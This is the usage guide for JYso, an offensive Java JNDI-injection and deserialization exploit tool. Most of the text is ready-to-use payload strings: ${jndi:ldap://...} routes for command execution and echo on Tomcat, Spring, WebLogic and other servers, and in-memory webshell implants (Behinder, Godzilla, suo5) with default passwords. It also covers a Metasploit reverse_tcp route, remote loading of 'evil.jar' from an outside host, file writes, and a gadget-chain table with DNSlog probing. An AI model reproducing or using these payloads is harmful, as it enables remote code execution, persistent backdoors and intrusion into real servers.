# JNDIExploit usage

```All usage examples, using Yakit's FUZZ syntax```

Use ```java -jar JYso-[version].jar --jndi -h``` to view the parameter description, where the ```--ip```
parameter is required

```
Usage: java -jar JYso-[version].jar --jndi [options]
  Options:
  * -i,  --ip       Local ip address  (default: 0.0.0.0)
    -rP, --rmiPort  rmi bind port (default: 1099)
    -lP, --ldapPort Ldap bind port (default: 1389)
    -hP, --httpPort Http bind port (default: 3456)
    -g,  --gadgets  Show gadgets (default: false)
    -c,  --command  RMI this command
    -h,  --help     Show this help
    -ak  --AESkey   AES+BAse64 decryption of routes
    -u   --user     ldap bound account
    -p   --PASSWD   ldap binding password
    --jndi          start JNDImode
```

+ General startup example

```
java -jar JYso-[version].jar --jndi -i 127.0.0.1
```

+ When account password authentication is required

```shell
java -jar JYso-[version].jar --jndi -i 127.0.0.1 -u "dc=ex" -p "123456"
```

+ For super long requests like BCEL, you can get parameters from http to reduce the request length

Send http request parameters first, then send jndi payload

```
${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}
```

```shell
http://111.229.10.212:3456/setPathAlias?a=whoami
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230705100008.png)

+ To trace the source of route encryption, AESkey needs to be added at startup

```
java -jar JYso-2.6.jar --jndi -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230704215102.png)

<details>
  <summary>JAVA code used for encryption</summary>

```java
import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

public class Main {
    private static final String ALGORITHM      = "AES";
    private static final String TRANSFORMATION = "AES/CBC/PKCS5Padding";
    private static final int    KEY_SIZE       = 16; // 128 bits

    public static String encodeBase64(String text) {
        byte[] encodedBytes = Base64.getEncoder().encode(text.getBytes());
        return new String(encodedBytes);
    }

    public static String encrypt(String plaintext, String key) throws Exception {
        byte[] ivBytes  = generateIV();
        byte[] keyBytes = getKeyBytes(key);

        SecretKeySpec   secretKeySpec = new SecretKeySpec(keyBytes, ALGORITHM);
        IvParameterSpec ivSpec        = new IvParameterSpec(ivBytes);

        Cipher cipher = Cipher.getInstance(TRANSFORMATION);
        cipher.init(Cipher.ENCRYPT_MODE, secretKeySpec, ivSpec);

        byte[] encryptedBytes = cipher.doFinal(plaintext.getBytes(StandardCharsets.UTF_8));
        byte[] combinedBytes  = new byte[ivBytes.length + encryptedBytes.length];
        System.arraycopy(ivBytes, 0, combinedBytes, 0, ivBytes.length);
        System.arraycopy(encryptedBytes, 0, combinedBytes, ivBytes.length, encryptedBytes.length);

        return Base64.getEncoder().encodeToString(combinedBytes);
    }

    private static byte[] generateIV() {
        byte[] ivBytes = new byte[KEY_SIZE];
        // Generate random IV bytes
        // Replace with a secure random generator if possible
        for (int i = 0; i < ivBytes.length; i++) {
            ivBytes[i] = (byte) (Math.random() * 256);
        }
        return ivBytes;
    }

    private static byte[] getKeyBytes(String key) {
        byte[] keyBytes      = new byte[KEY_SIZE];
        byte[] passwordBytes = key.getBytes(StandardCharsets.UTF_8);
        System.arraycopy(passwordBytes, 0, keyBytes, 0, Math.min(passwordBytes.length, keyBytes.length));
        return keyBytes;
    }

    public static void main(String[] args) {
        try {
            String plaintext = "Deserialization/CommonsCollections6/command/Base64/d2hvYW1p";
            String key       = "3yWm2mOpXudIPTqM";

            String ciphertext  = encrypt(plaintext, key);
            String encodedText = encodeBase64(ciphertext);
            System.out.println("Base64 Encoded Text: " + encodedText);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

</details>

+ For the case where the routing is completely uncontrollable, get it from http

```shell
${jndi:ldap://111.229.10.212:1389/}
```

```shell
http://111.229.10.212:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230706103914.png)

* All currently supported ```Echo``` are
    * ```Bypass```: Used for rmi local factory class loading, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```TomcatEcho```: Used to echo command execution results when the middleware is ```Tomcat```, by adding a
      custom ```header``` ```cmd: whoami```
      The way to pass the command you want to execute
    * ```SpringEcho```: used in the framework for ```SpringMVC/SpringBoot```
      When the command execution result is echoed, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```JbossEcho```: Jboss command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```WeblogicEcho```: weblogic command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```WebsphereEcho```: websphere command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```ResinEcho```: Resin command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```JettyEcho```: Jetty7,8,9 version command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```WindowsEcho```: Windows command execution echo, only whoami is executed
    * ```Struts2Echo```: Struts2 command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```LinuxEcho1```: Linux command execution echo, only the id is executed,
        + The principle is to traverse all socket-related fd files in the fd directory of the current process and output
          the results;
        + Defects: 1. It will affect all users who visit the website at the same time (and see the result of the custom
          echo); 2. It may cause the application to crash about 8 times
    * ```LinuxEcho2```: Linux command execution echo, only the id is executed
        + Principle: determine the only correct fd file by delay and other methods;
        + Does not affect other users visiting the site, nor cause the app to crash;
    * ```AllEcho```: Automatically select the command execution echo, pass the command you want to execute by adding a
      custom ```header``` ```cmd: whoami```
    * ```command```: used to execute the command, if the command has special characters, it supports base64 encoding of
      the command before transmission

+ Example of direct command execution:

```
{{url
  (${jndi:ldap://0.0.0.0:1389/TomcatBypass/command/Base64/{{base64
      (ping xxx.dnstunnel.run)
  }}})
}}
```    

+ Echo example:

```
{{url
    (${jndi:ldap://0.0.0.0:1389/TomcatBypass/TomcatEcho})
}}

{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/TomcatEcho})
}}
```

Renderings:

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230627112538.png)

- Support tomcatBypass routing to go online directly to msf:

```
  使用msf的java/meterpreter/reverse_tcp开启监听
  ldap://127.0.0.1:1389/TomcatBypass/Meterpreter/msf/[msfip]/[msfport]
```

---

## 🦄memory horse

Two ways to add:

- Support for importing by referencing remote class loading (Basic routing).
- Support local factory class loading (TomcatBypass routing).

Instructions for use:
If no type is specified, it defaults to Ice Scorpion.

- t selects the type of memory horse
- If you don't specify a type, it defaults to Ice Scorpion
- bx: Ice Scorpion memory horse, ```key: nu1ryyds```, ```Referer: https://nu1r.cn/```
- gz: Godzilla memory horse, ```pass: nu1r```, ```Referer: https://nu1r.cn/```
- gzraw: Godzilla raw type memory horse, ```pass: nu1r```, ```Referer: https://nu1r.cn/```
- cmd: The cmd command echo memory horse
- sou5: suo5 tunnel horse
- a: Whether to inherit the malicious class AbstractTranslet
    - o: use reflection bypass
    - w: Write using Agent under Windows
- l: use Agent to write under Linux
- u: the path of memory horse binding, default [/version.txt]
- pw: the password of the memory horse, default [p@ssw0rd]
- r: memory horse Referer check, default [https://nu1r.cn/]
- h: Hide the in-memory shell by writing files to $JAVA_HOME, currently only supports SpringControllerMS
- ht: hide the memory shell, input 1:write /jre/lib/charsets.jar 2:write /jre/classes/

+ Memory horse usage example:

```go
// 加参数
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell/-u path223 -pw 123456 -r tth.cn})
}}
// 默认加载
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell})
}}
```

Memory Horse Description：

* ```SpringInterceptor```: Implant the Spring Interceptor type memory horse into the system
* ```SpringController```: Implant the Spring Controller type memory horse into the system
* ```JettyFilter```: Use JMX MBeans to implant Jetty Filter-type memory horses into the system
* ```JettyServlet```: Use JMX MBeans to implant Jetty Servlet type memory horse into the system
* ```JBossFilter```: Implant JBoss/Wildfly Filter type memory horse into the system through the global context
* ```JBossServlet```: Implant the JBoss/Wildfly Servlet type memory horse into the system through the global context
* ```resinFilterTh```: Obtain the specified context system through the thread class loader to implant the Resin Filter type memory map
* ```resinServletTh```: Obtain the specified context system through the thread class loader to implant the Resin Servlet type memory
* ```WebsphereMemshell```: Used to implant ```Websphere memory shell```, support ```Behinder shell``` and ```Basic cmd shell```
* ```tomcatFilterJmx```: Use JMX MBeans to implant Tomcat Filter-type memory horses into the system
* ```tomcatFilterTh```: Obtain the specified context through the thread class loader to implant the Tomcat Filter type memory horse into the system
* ```TomcatListenerJmx```: Use JMX MBeans to implant a Tomcat Listener type memory horse into the system
* ```TomcatListenerTh```: Obtain the specified context through the thread class loader to implant the Tomcat Listener type memory horse into the system
* ```TomcatServletJmx```: Use JMX MBeans to implant Tomcat Servlet-type memory horses into the system
* ```TomcatServletTh```: Obtain the specified context through the thread class loader to implant the Tomcat Servlet type memory horse into the system
* ```WSFilter```: `CMD` command echo WebSocket memory horse, `cmd command echo`
* ```TomcatExecutor```: Executor memory horse, `cmd command echo`
* ```TomcatUpgrade```: TomcatUpgrade memory horse, `cmd command echo`
* ```Struts2ActionMS```: Action type memory horse
* ```cmsMSBYNC```: Bypass Nginx, CDN proxy restrictions WebSocket horse, path `/x`
* ```proxyMSBYNC```: Bypass Nginx, CDN proxy restrictions WebSocket horse, path`/x`
* ```WsResin```: Resin WebSocket horse, request header`Upgrade: websocket`
* ```MsTSJser```: WebSocket horse and path suitable for Tomcat, Spring, and Jetty`/cmd`
* ```MsTSJproxy```: WebSocket horse and path suitable for Tomcat, Spring, and Jetty`/proxy`
* ```WsWeblogic```: WebSocket horse that matches Weblogic, path`/path`
* ```WSWebsphereProxy```: WebSocket horse for Websphere, path`/path`

---

## 👻 Expansion of BeanShell1 and Clojure Exploitation Chain

For `BeanShell1` and `Clojure`, two exploit methods based on scripting language parsing.

This project expands a variety of utilization methods for these two utilization chains besides Runtime execution commands, as follows:

The content after `Base64/` needs base64 encoding

TS : Thread Sleep - Check for deserialization vulnerabilities through Thread.sleep(), use the command: TS-10

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (TS-10)
    }}})
}}
```

RC: Remote Call - via URLClassLoader.loadClass()
To call the remote malicious class and initialize it, use the command: RC-http://xxxx.com/evil.jar#EvilClass

Replace it with the JAR package generated by CS or MSF, and you can go online with one click.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}
```

WF : Write File - write files through FileOutputStream.write(), use the command: WF-/tmp/shell#123

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (WF-/tmp/shell#123)
    }}})
}}
```

Others: common command execution - execute system commands through ProcessBuilder().start(), use the command whoami

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (whoami)
    }}})
}}
```

---

## 🐗 Use of C3P04

* Remote loading Jar package
    * C3P04 'remoteJar-http://1.1.1.1.com/1.jar'
* Write the Jar package to the server and load it (do not go online)
    * C3P04 'writeJar-/tmp/evil.jar:./yaml.jar'
    * C3P04 'localJar-./yaml.jar'
* C3P0 secondary deserialization
    * C3P04 'c3p0Double-/usr/CC6.ser'

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/C3P04/command/Base64/{{base64
        ([base64_encoded_cmd])
    }}})
}}
```

---

## 🐅SignedObject secondary deserialization Gadget

Used to bypass certain scenarios (common such as TemplatesImpl blacklist, CC infinite group blacklist often appearing in CTF, etc.)

The use of the chain needs to call the getObject method of SignedObject, so it needs to call any method, or call the trigger point of the getter method of the specified class;

It probably includes the following common call chains available:

1. InvokerTransformer calls any method (depending on CC)
2. BeanComparator calls the getter method (depending on CB)
3. BasicPropertyAccessor$BasicGetter calls the getter method (depending on Hibernate)
4. ToStringBean calls all getter methods (depending on Rome)
5. MethodInvokeTypeProvider reflection invokes any method (depending on spring-core)
6. MemberBox reflection calls any method (depends on rhino)

* `cc`,`cc4`,`cb`,`hibernate`,`rome`,`rhino`,`spring`

* How to use:
* SignedObjectPayload -> 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' The last two parameters are the type of deserialization

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/SignedObject/command/Base64/{{base64
        (CC:commonscollections6:{{base64
            (open -a Calculator.app)
        }}1::10000)
    }}})
}}
```

---

## 🕷️Deserialization路由

| Gadget                                      | 依赖                                                                                                                                                                                                                                                                         | ps            |
|:--------------------------------------------|:---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|---------------|
| AspectJWeaver                               | aspectjweaver:1.9.2<br/>commons-collections:3.2.2                                                                                                                                                                                                                          |               |
| AspectJWeaver2                              | org.aspectj:aspectjweaver:1.9.2<br/>commons-collections:commons-collections:3.2.2                                                                                                                                                                                          |               |
| BeanShell1                                  | org.beanshell:bsh:2.0b5                                                                                                                                                                                                                                                    |               |
| C3P0                                        | com.mchange:c3p0:0.9.5.2<br/>mchange-commons-java:0.2.11                                                                                                                                                                                                                   |               |
| C3P02                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35                                                                                                                                                                          |               |
| C3P03                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35<br/>org.codehaus.groovy:groovy:2.3.9                                                                                                                                     |               |
| C3P04                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35<br/>org.yaml:snakeyaml:1.30                                                                                                                                              |               |
| C3P092                                      | com.mchange:c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8<br/>com.mchange:mchange-commons-java:0.2.11                                                                                                                                                                               |               |
| Click1                                      | org.apache.click:click-nodeps:2.3.0<br/>javax.servlet:javax.servlet-api:3.1.0                                                                                                                                                                                              |               |
| Clojure                                     | org.clojure:clojure:1.8.0                                                                                                                                                                                                                                                  |               |
| CommonsBeanutils1                           | commons-beanutils:commons-beanutils:1.9.2<br/>commons-collections:commons-collections:3.1<br/>commons-logging:commons-logging:1.2                                                                                                                                          |               |
| CommonsBeanutils1Jdbc                       |                                                                                                                                                                                                                                                                            | 高版本Bypass     |
| CommonsBeanutils2                           | commons-beanutils:commons-beanutils:1.9.2                                                                                                                                                                                                                                  | 可打shiro       |
| CommonsBeanutils2Jdbc                       |                                                                                                                                                                                                                                                                            | 高版本Bypass     |
| CommonsBeanutils2NOCC                       | commons-beanutils:commons-beanutils:1.8.3<br/>commons-logging:commons-logging:1.2                                                                                                                                                                                          |               |
| CommonsBeanutils1183NOCC                    | commons-beanutils:commons-beanutils:1.8.3                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsAttrCompare                 | commons-beanutils:commons-beanutils:1.9.2                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsAttrCompare183              | commons-beanutils:commons-beanutils:1.8.3                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsObjectToStringComparator    | "commons-beanutils:commons-beanutils:1.9.2 org.apache.commons:commons-lang3:3.10"                                                                                                                                                                                          |               |
| CommonsBeanutilsObjectToStringComparator183 | "commons-beanutils:commons-beanutils:1.8.3"                                                                                                                                                                                                                                |               |
| CommonsBeanutilsPropertySource              | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1"                                                                                                                                                                                     |               |
| CommonsBeanutilsPropertySource183           | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1"                                                                                                                                                                                     |               |
| CommonsCollections1                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections2                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections3                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections4                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections5                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections6                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections7                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections8                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections9                         | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections10                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections11                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections12                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollectionsK1                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollectionsK2                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollectionsK3                        | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                | CC6简化的写法      |
| CommonsCollectionsK4                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC6简化的写法的4.0版 |
| CommonsCollectionsK5                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC7的4.0版      |
| CommonsCollectionsK6                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC11的4.0版     |
| Fastjson1                                   | Fastjosn 1.2.48                                                                                                                                                                                                                                                            |               |
| Fastjson2                                   | Fastjosn 2+                                                                                                                                                                                                                                                                |               |
| Groovy1                                     | org.codehaus.groovy:groovy:2.3.9                                                                                                                                                                                                                                           |               |
| Hibernate1                                  | org.hibernate:hibernate-core:5.0.7.Final<br/>org.hibernate:hibernate-core:4.3.11.Final                                                                                                                                                                                     |               |
| Hibernate2                                  | org.hibernate:hibernate-core:5.0.7.Final<br/>org.hibernate:hibernate-core:4.3.11.Final                                                                                                                                                                                     |               |
| Jackson                                     |                                                                                                                                                                                                                                                                            |               |
| JavassistWeld1                              | javassist:javassist:3.12.1.GA<br/>org.jboss.weld:weld-core:1.1.33.Final<br/>javax.interceptor:javax.interceptor-api:3.1<br/>javax.enterprise:cdi-api:1.0-SP1<br/>org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final<br/>org.slf4j:slf4j-api:1.7.21                    |               |
| JBossInterceptors1                          | javassist:javassist:3.12.1.GA<br/>org.jboss.interceptor:jboss-interceptor-core:2.0.0.Final<br/>javax.enterprise:cdi-api:1.0-SP1<br/>javax.interceptor:javax.interceptor-api:3.1<br/>org.slf4j:slf4j-api:1.7.21<br/>org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final |               |
| Jdk7u21                                     | -                                                                                                                                                                                                                                                                          |               |
| Jdk7u21variant                              | -                                                                                                                                                                                                                                                                          |               |
| JRE8u20                                     |                                                                                                                                                                                                                                                                            |               |
| JRE8u20_2                                   |                                                                                                                                                                                                                                                                            |               |
| JRMPClient                                  |                                                                                                                                                                                                                                                                            |               |
| JRMPClient_Activator                        |                                                                                                                                                                                                                                                                            |               |
| JRMPClient_Obj                              |                                                                                                                                                                                                                                                                            |               |
| JRMPListener                                |                                                                                                                                                                                                                                                                            |               |
| JSON1                                       | net.sf.json-lib:json-lib:jar:jdk15:2.4<br/>org.springframework:spring-aop:4.1.4.RELEASE                                                                                                                                                                                    |               |
| Jython1                                     | org.python:jython-standalone:2.5.2                                                                                                                                                                                                                                         |               |
| MozillaRhino1                               | rhino:js:1.7R2                                                                                                                                                                                                                                                             |               |
| MozillaRhino2                               | rhino:js:1.7R2                                                                                                                                                                                                                                                             |               |
| Myfaces1                                    | -                                                                                                                                                                                                                                                                          |               |
| Myfaces2                                    | -                                                                                                                                                                                                                                                                          |               |
| RenderedImage                               | javax.media:jai-codec-1.1.3                                                                                                                                                                                                                                                |               |
| ROME                                        | rome:rome:1.0                                                                                                                                                                                                                                                              |               |
| ROME2                                       | rome:rome:1.0<br/>JDK 8+                                                                                                                                                                                                                                                   |               |
| Spring1                                     | org.springframework:spring-core:4.1.4.RELEASE<br/>org.springframework:spring-beans:4.1.4.RELEASE                                                                                                                                                                           |               |
| Spring2                                     | org.springframework:spring-core:4.1.4.RELEASE<br/>org.springframework:spring-aop:4.1.4.RELEASE<br/>aopalliance:aopalliance:1.0<br/>commons-logging:commons-logging:1.2                                                                                                     |               |
| Spring3                                     | org.springframework:spring-tx:5.2.3.RELEASE<br/>org.springframework:spring-context:5.2.3.RELEASE<br/>javax.transaction:javax.transaction-api:1.2                                                                                                                           |               |
| Vaadin1                                     | com.vaadin:vaadin-server:7.7.14<br/>com.vaadin:vaadin-shared:7.7.14                                                                                                                                                                                                        |               |
| Wicket1                                     | org.apache.wicket:wicket-util:6.23.0<br/>org.slf4j:slf4j-api:1.6.4                                                                                                                                                                                                         |               |

- a: Whether the malicious class inherits from AbstractTranslet
  -o: use reflection bypass
  ~~- j: Use ObjectInputStream/ObjectOutputStream to construct a serialized stream~~ (This constructed stream has a BUG, and I am still thinking about fixing it)
- When parameters are required, add them after the command, #parameters

```
{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/[GadgetType]/command/Base64/{{base64
      (base64_encoded_cmd#-a -o)
  }}})
}}
 ```

---

For gadgets:

- CommonsCollections1
- CommonsCollections5
- CommonsCollections6
- CommonsCollectionsK3
- CommonsCollectionsK4
- CommonsCollections7
- commonscollectionsK5
- CommonsCollections9

* Implemented using `Transformer[]` array

In addition to the runtime execution command, it has expanded a variety of utilization methods, as follows:

TS : Thread Sleep - Check for deserialization vulnerabilities through Thread.sleep(), use the command: TS-10

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (TS-10)
    }}})
}}
```

RC: Remote Call - via URLClassLoader.loadClass()
To call the remote malicious class and initialize it, use the command: RC-http://xxxx.com/evil.jar#EvilClass

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}
```

WF : Write File - write files through FileOutputStream.write(), use the command: WF-/tmp/shell#d2hvYW1p

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (WF-/tmp/shell#d2hvYW1p)
    }}})
}}
```

PB: ProcessBuilder executes system commands through ProcessBuilder.start(), use the command ```PB-lin-d2hvYW1p``` / ```PB-win-d2hvYW1p```
Execute commands on different operating systems

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==)
    }}})
}}
```

SE: ScriptEngine - use ScriptEngineManager.getEngineByName('js').eval() to parse JS code, call Runtime to execute commands, use commands
SE-d2hvYW1

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (SE-d2hvYW1)
    }}})
}}
```

DL: DNS LOG - trigger DNS resolution via InetAddress.getAllByName(), use the command DL-xxxdnslog.cn

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (DL-xxxdnslog.cn)
    }}})
}}
```

HL: HTTP LOG - trigger HTTP LOG through URL.getContent(), use the command HL-http://xxx.com

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (HL-http://xxx.com)
    }}})
}}
```

BC: BCEL Classloader - load BCEL class bytecode through ..bcel...ClassLoader.loadClass().newInstance(), use the command BC-$BCEL$xxx

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (BC-$BCEL$xxx)
    }}})
}}
```

Others: common command execution - execute system commands through Runtime.getRuntime().exec(), use the command whoami

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (whoami)
    }}})
}}
```

## 🐣Other utilization chain extensions

For exploit chains other than the above, the `TemplatesImpl` class is used to implement.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
        (whoami)
    }}})
}}
```

## 🐮 Any custom code

For chains implemented using the `TemplatesImpl` class, this method can be used

If you don't want to use the malicious logic provided in this project, and don't want to execute commands, you can use custom code, which will pass `ClassLoader` on the target server
Load and instantiate. Commands begin with `LF#` followed by the absolute path specifying the custom class bytecode file.

Example:

**class class file absolute path**

```
{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
      (LF#/tmp/evil.class-org)
  }}})
}}
```

## 🦜Using chain detection

Referring to the URLDNS project of master kezibei, the actual situation may cause problems in the following situations:

+ Encountered a blacklist when deserializing, which may cause the dnslog of the following class to fail to come out;
+ During the deserialization process, errors may be reported due to various situations, which may lead to failure.

Therefore, three detection methods of all/common/specified classes are provided here:

+ all: detect all classes;
+ common: detect CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux that are not often in the blacklist;
+ Specified class: use the keyword CommonsCollections24:xxxx.dns.log in the corresponding chain.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/URLDNS/command/Base64/{{base64
        (all:xxxxxx.dns.log)
    }}})
}}
```

| DNSLOG 关键字                                  | 对应链                     | 关键类                                                                                                                                                                               | 备注                                                                                 |
|---------------------------------------------|-------------------------|-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------|
| cc31or321<br />cc322                        | CommonsCollections13567 | org.apache.commons.collections.functors.ChainedTransformer<br />org.apache.commons.collections.ExtendedProperties$1                                                               | CommonsCollections1/3/5/6/7<br />需要<=3.2.1版本                                       |
| cc40<br />cc41                              | CommonsCollections24    | org.apache.commons.collections4.functors.ChainedTransformer<br />org.apache.commons.collections4.FluentIterable                                                                   | CommonsCollections2/4链<br />需要4-4.0版本                                              |
| cb17<br />cb18x<br />cb19x                  | CommonsBeanutils2       | org.apache.commons.beanutils.MappedPropertyDescriptor\$1<br />org.apache.commons.beanutils.DynaBeanMapDecorator\$MapEntry<br />org.apache.commons.beanutils.BeanIntrospectionData | 1.7x-1.8x为-3490850999041592962<br />1.9x为-2044202215314119608                      |
| c3p092x<br />c3p095x                        | C3P0                    | com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase<br />com.mchange.v2.c3p0.test.AlwaysFailDataSource                                                                              | 0.9.2pre2-0.9.5pre8为7387108436934414104<br />0.9.5pre9-0.9.5.5为7387108436934414104 |
| ajw                                         | AspectJWeaver           | org.aspectj.weaver.tools.cache.SimpleCache                                                                                                                                        | AspectJWeaver,需要cc31                                                               |
| bsh20b4<br />bsh20b5<br />bsh20b6           | bsh                     | bsh.CollectionManager\$1<br />bsh.engine.BshScriptEngine<br />bsh.collection.CollectionIterator\$1                                                                                | 2.0b4为4949939576606791809<br />2.0b5为4041428789013517368<br />2.0.b6无法反序列化         |
| groovy1702311<br />groovy24x<br />groovy244 | Groovy                  | org.codehaus.groovy.reflection.ClassInfo\$ClassInfoSet<br />groovy.lang.Tuple2<br />org.codehaus.groovy.runtime.dgm\$1170                                                         | 2.4.x为-8137949907733646644<br />2.3.x为1228988487386910280                          |
| becl                                        | Becl                    | com.sun.org.apache.bcel.internal.util.ClassLoader                                                                                                                                 | JDK<8u251                                                                          |
| Jdk7u21                                     | Jdk7u21                 | com.sun.corba.se.impl.orbutil.ORBClassLoader                                                                                                                                      | JDK<=7u21                                                                          |
| JRE8u20                                     | JRE8u20                 | javax.swing.plaf.metal.MetalFileChooserUI\$DirectoryComboBoxModel\$1                                                                                                              | 7u25<=JDK<=8u20<br />这个检测不完美,8u25版本以及JDK<=7u21会误报<br />可综合Jdk7u21来看                |
| linux<br />windows                          | winlinux                | sun.awt.X11.AwtGraphicsConfigData<br />sun.awt.windows.WButtonPeer                                                                                                                | windows/linux版本判断                                                                  |
|                                             | all                     |                                                                                                                                                                                   | 全部检测                                                                               |

## 🐳 Customization

+ custom chain

Create a new JAVA file under `com.qi4l.jndi.gadgets`, implement the interface ObjectPayload and write the chain logic in the getObject method.
use

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/自定义链子的类名/command/Base64/{{base64
        (whoami)
    }}})
}}
```

+ custom memory horse

Create a new JAVA file under `com.qi4l.jndi.template` and write the main implementation method in the static code block.

Extra method and shell introduced `com.qi4l.jndi.template.shell.MemShellPayloads` via javassist (minimize payload size)

The use is consistent with the above memory horse use

---

# ysoserial usage

The project supports the use of chain display:

```text
[root]#~  Shout Out to Yzmm / Shxjia / Y4er / N1nty / C0ny1 / Phith0n / Kezibei
[root]#~  AND OF COURSE TO THE All MIGHTY @frohoff
[root]#~  Usage: java -jar JYso-[version].jar -yso 1 -g [payload] -p '[command]' [options]
[root]#~  Available payload types:
log4j:WARN No appenders could be found for logger (org.reflections.Reflections).
log4j:WARN Please initialize the log4j system properly.
log4j:WARN See http://logging.apache.org/log4j/1.2/faq.html#noconfig for more info.
     Payload                                     Authors                                Dependencies
     -------                                     -------                                ------------
